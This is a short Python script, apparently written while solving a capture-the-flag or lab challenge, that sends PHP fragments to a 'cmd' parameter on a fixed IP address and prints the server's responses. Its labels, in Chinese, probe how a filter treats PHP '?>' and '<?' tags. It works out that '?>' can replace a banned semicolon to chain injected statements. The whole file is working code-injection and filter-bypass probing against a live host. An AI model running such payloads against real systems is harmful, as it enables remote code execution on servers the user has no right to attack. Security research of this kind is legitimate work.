import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, php):
    url=T+"?cmd="+urllib.parse.quote(php, safe="")
    b=urllib.request.urlopen(url, timeout=25).read()
    net=b[80:]
    print(f"[{label:22}] php={php!r:34}\n{'':22} 回显={net[:110]!r}")

print("=== ?> 之后是什么模式 ===")
run("?> 后面写 PHP 语句",  "?>print(1)")
run("?> 后面写 HTML",      "?>HELLO")
run("?> 后面再开一队",     "?>HELLO<?print(2)")
run("中间还能夹标签",       "?>A<br>B<?print(3)")
print("=== 判据那条路: 必须有 ? 或 > ===")
run("print(1) 无 ?>",      "print(1)")
run("print(1)?> 有 ?>",    "print(1)?>")
run("print(1)> 只有 >",    "print(1)>")
run("print(1)? 只有 ?",    "print(1)?")
print("=== ?> 当分号: 替代被禁的 ; ===")
run("想连两句(用;被禁)",   "print(1);print(2)")
run("改用 ?> 连",          "print(1)?><?print(2)")
